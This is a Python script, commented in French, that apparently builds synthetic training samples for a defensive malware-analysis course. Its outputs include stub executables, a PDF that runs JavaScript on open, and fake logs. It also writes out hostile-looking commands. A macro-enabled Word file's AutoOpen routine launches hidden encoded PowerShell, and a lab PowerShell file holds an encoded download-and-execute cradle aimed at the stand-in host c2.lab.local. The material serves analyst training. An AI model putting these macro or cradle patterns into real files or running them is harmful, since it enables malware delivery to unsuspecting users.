#!/usr/bin/env python3
"""Génère les échantillons BÉNINS synthétiques des labs BTL2 dans <dest>/labNN/.
Aucun malware réel. Appelé par install-samples.sh."""
import base64
import json
import os
import struct
import sys
import textwrap
import zipfile

DEST = sys.argv[1] if len(sys.argv) > 1 else os.path.expanduser("~/samples")


def w(p, data):
    os.makedirs(os.path.dirname(p), exist_ok=True)
    mode = "wb" if isinstance(data, bytes) else "w"
    open(p, mode).write(data)


def pe(dotnet=False, pad=0x200):
    mz = bytearray(b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x40)).ljust(0x40, b"\x00")
    coff = struct.pack("<HHIIIHH", 0x14c, 1, 0, 0, 0, 0xE0, 0x102)
    opt = struct.pack("<H", 0x10b) + b"\x00" * (0xE0 - 2)
    sect = struct.pack("<8sIIIIIIHHI", b".text", 0x1000, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020)
    tag = b"mscoree.dll\x00.NETFramework\x00" if dotnet else b"kernel32.dll\x00"
    return bytes(mz) + b"PE\x00\x00" + coff + opt + sect + b"\x90" * pad + tag


def pdf():
    return (b"%PDF-1.5\n1 0 obj<</Type/Catalog/OpenAction 2 0 R/Pages 3 0 R>>endobj\n"
            b"2 0 obj<</S/JavaScript/JS(app.alert\\('lab'\\);)>>endobj\n"
            b"3 0 obj<</Type/Pages/Kids[]/Count 0>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF")


def docm(p):
    os.makedirs(os.path.dirname(p), exist_ok=True)
    vba = (b"Attribute VB_Name=\"Module1\"\r\nSub AutoOpen()\r\n"
           b"  Shell \"powershell -nop -w hidden -enc <b64>\", vbHide\r\n"
           b"  x = \"http://c2.lab.local/stage2\"\r\nEnd Sub\r\n")
    ct = ('<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
          '<Default Extension="xml" ContentType="application/xml"/>'
          '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>'
          '<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>')
    doc = ('<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
           '<w:body><w:p><w:r><w:t>SYNDRAKON benign macro lab</w:t></w:r></w:p></w:body></w:document>')
    with zipfile.ZipFile(p, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", ct)
        z.writestr("word/document.xml", doc)
        z.writestr("word/vbaProject.bin", vba)


def ole(p):
    os.makedirs(os.path.dirname(p), exist_ok=True)
    hdr = bytes.fromhex("D0CF11E0A1B11AE1") + b"\x00" * (512 - 8)
    macro = b"AutoOpen\x00Shell\x00powershell -nop -enc <b64>\x00http://c2.lab.local/a\x00"
    open(p, "wb").write(hdr + macro + b"\x00" * 256)


d = DEST
w(f"{d}/lab01/btl2_trainer.exe", pe())
with zipfile.ZipFile(f"{d}/lab01/btl2_trainer.zip", "w") as z:
    z.write(f"{d}/lab01/btl2_trainer.exe", "btl2_trainer.exe")
w(f"{d}/lab02/sample.exe", pe())
w(f"{d}/lab02/btl2_trainer.yar", 'rule BTL2 { strings: $a="SYNDRAKON-BENIGN-LAB" condition: $a }\n')
w(f"{d}/lab03/procmon_capture.csv",
  "Time,PID,Process,Operation,Path,Detail\n10:00:01,4120,invoice.exe,Process Create,C:\\x\\invoice.exe,parent=explorer.exe\n"
  "10:00:02,4120,invoice.exe,RegSetValue,HKCU\\...\\Run\\Updater,C:\\x\\u.exe\n10:00:03,4120,invoice.exe,TCP Connect,c2.lab.local:443,-\n")
w(f"{d}/lab04/autoruns_export.csv",
  "Entry Location,Entry,Image Path,Signed\nHKCU\\...\\Run,Updater,C:\\x\\u.exe,No\nTask Scheduler,\\OneDriveSync,C:\\ProgramData\\s.exe,No\n")
w(f"{d}/lab05/sample.exe", pe())
w(f"{d}/lab06/sample.pdf", pdf())
w(f"{d}/lab07/obf.pdf", pdf())
w(f"{d}/lab07/embedded.pdf", pdf())
w(f"{d}/lab07/dropped.bin", pe(pad=0x80))
docm(f"{d}/lab08/sample.docm")
w(f"{d}/lab11/unknown.bin", pe())
w(f"{d}/lab12/unknown.pdf", pdf())
ole(f"{d}/lab13/unknown.doc")
w(f"{d}/lab14/constructs.exe", pe())
w(f"{d}/lab15/hexclave.bin", pe())
w(f"{d}/lab16/extra_sample.exe", pe())
w(f"{d}/lab17/dotnet_sample.exe", pe(dotnet=True))
w(f"{d}/lab18/shellcode.bin", b"\x90" * 16 + b"\xe8\x00\x00\x00\x00\x58\x83\xc0\x0a\xcc" + os.urandom(24))
enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://c2.lab.local/a')".encode("utf-16-le")).decode()
w(f"{d}/lab19/payload.ps1", f"powershell -nop -w hidden -enc {enc}\n")
w(f"{d}/lab20/prefetch_amcache.csv", "Artifact,Name,Path,FirstRun\nPrefetch,INVOICE.EXE,C:\\x\\invoice.exe,2026-01-10\n")
w(f"{d}/lab21/autoruns_services_tasks.csv", "Type,Name,Path,Signed\nService,WinUpdSvc,C:\\ProgramData\\s.exe,No\n")
w(f"{d}/lab22/linux_persistence.csv", "Type,Entry,Detail\ncron,/etc/cron.d/u,* * * * * root /tmp/.u\n")
w(f"{d}/lab23/auth.log", "\n".join(
    "Jan 10 10:00:%02d host sshd[%d]: Failed password for root from 10.10.20.9 port %d ssh2" % (s, 2000 + s, 40000 + s)
    for s in range(1, 21)) + "\n")
w(f"{d}/lab24/events.jsonl",
  '{"EventID":4688,"Image":"powershell.exe","CommandLine":"-enc <b64>","Parent":"winword.exe"}\n')
conns = '{"connections":[\n' + ",\n".join(
    '  {"src":"10.0.0.5","dst":"c2.lab.local","ts":%d,"bytes":512}' % (i * 60) for i in range(8)) + "\n]}\n"
w(f"{d}/lab25/connexions.json", conns)
w(f"{d}/lab31/connexions.json", conns)
w(f"{d}/lab26/empire_http.log", "GET /admin/get.php 200 (MSIE)\nPOST /news.php 200 beacon 5s jitter 0.1\n")
w(f"{d}/lab27/artifacts_collection.json", '{"host":"WIN-07","artifacts":[{"name":"Autoruns","hits":2}]}\n')
search = ('{"events":[{"source":"sysmon","src_ip":"10.10.20.9","url":"/admin","EventID":4688},'
          '{"source":"sysmon","src_ip":"10.10.20.9","url":"/login","EventID":4625}],"query":"source=sysmon url=admin"}\n')
w(f"{d}/lab28/search.json", search)
w(f"{d}/lab29/search.json", search)
w(f"{d}/lab30/operation.yaml", "adversary: discovery\nabilities: [T1082, T1057]\n")
for lab in ("lab32", "lab36"):
    w(f"{d}/{lab}/targets.txt", "10.10.20.0/24\n10.10.20.30\n")
w(f"{d}/lab34/webtargets.txt", "http://10.10.20.30\n")
w(f"{d}/lab35/webtargets.txt", "http://10.10.20.40\n")
# rapport de sandbox bénin synthétique (analyse dynamique — schéma Cuckoo/CAPE)
sandbox = {
    "sandbox": "CAPE", "info": {"duration": 120},
    "behavior": {"processes": [
        {"pid": 4120, "process_name": "invoice.exe", "command_line": "invoice.exe", "ppid": 600},
        {"pid": 4500, "process_name": "powershell.exe",
         "command_line": "powershell -nop -w hidden -enc <b64>", "ppid": 4120}],
        "summary": {"mutexes": ["Global\\btl2-lab"], "keys": ["HKCU\\...\\Run\\Updater"]}},
    "network": {"hosts": ["10.10.20.9"], "dns": [{"request": "c2.lab.local"}],
                "http": [{"host": "c2.lab.local", "uri": "http://c2.lab.local/stage2"}]},
    "dropped": [{"name": "stage2.bin"}],
    "signatures": [
        {"name": "Injects code into a remote process", "severity": 3, "ttp": ["T1055"]},
        {"name": "Beacons to C2 over HTTP", "severity": 3, "attack": ["T1071.001"]},
        {"name": "Creates a Run key for persistence", "severity": 2, "ttp": ["T1547.001"]}]}
w(f"{d}/sandbox/report.json", json.dumps(sandbox, indent=2))
w(f"{d}/lab33/epss.csv", "cve,epss,percentile\nCVE-2021-44228,0.97552,0.99999\n")
w(f"{d}/lab33/known_exploited_vulnerabilities.json",
  '{"title":"CISA KEV (échantillon)","count":1,"vulnerabilities":[{"cveID":"CVE-2017-0144"}]}\n')
print(f"OK — échantillons bénins générés dans {d}")
